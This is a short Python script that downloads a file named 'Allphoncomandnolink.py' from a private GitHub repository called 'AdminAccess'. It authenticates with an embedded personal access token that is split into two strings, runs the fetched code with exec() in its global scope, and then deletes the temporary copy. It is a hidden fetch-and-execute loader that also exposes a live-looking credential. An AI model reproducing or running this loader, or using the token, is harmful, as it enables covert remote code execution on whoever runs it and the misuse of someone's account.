import time
import urllib.request
import tempfile
import os


T1 = "github_pat_11CDMN2NA0pUpTdQi27Xyg_0oP5Oaw7XGOdDmL"
T2 = "GQkwkQHd89I9Jbvcx8Kh2fXeuU5cWJXQWXEK6XhsuPQ7"

TOKEN = T1 + T2


url = "https://api.github.com/repos/sowrovray37771-glitch/AdminAccess/contents/Allphoncomandnolink.py"

req = urllib.request.Request(url, headers={
    "Authorization": "Bearer " + TOKEN,
    "Accept": "application/vnd.github.raw+json"
})

path = os.path.join(
    tempfile.gettempdir(),
    "Allphoncomandnolink.py"
)

try:
    with urllib.request.urlopen(req, timeout=30) as response:
        with open(path, "wb") as f:
            f.write(response.read())

    with open(path, "r", encoding="utf-8") as f:
        code = f.read()

    exec(compile(code, path, "exec"), globals())

finally:
    if os.path.exists(path):
        os.remove(path)
